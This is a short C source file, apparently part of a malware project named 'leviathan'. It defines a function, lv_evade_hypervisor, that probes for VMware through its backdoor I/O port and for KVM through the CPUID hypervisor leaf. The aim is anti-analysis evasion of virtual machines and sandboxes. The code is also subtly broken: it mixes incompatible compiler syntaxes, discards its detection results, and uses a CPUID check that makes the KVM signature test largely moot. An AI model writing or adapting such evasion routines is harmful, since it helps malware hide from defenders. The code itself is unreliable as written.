#include "../include/leviathan.h"
void lv_evade_hypervisor(void){__try{__asm__("mov eax,0x564D5868;mov ecx,0xA;mov dx,0x5658;in eax,dx");}__except(1){}__try{__asm__("mov eax,0x564D5868;mov ecx,0xA;mov dx,0x5659;in eax,dx");}__except(1){}int c[4];__cpuid(c,0x40000000);if(c[0]>=0x40000000)return;__cpuid(c,0x40000000);if(memcmp(&c[1],"KVMKVMKVM",8)==0)return;}
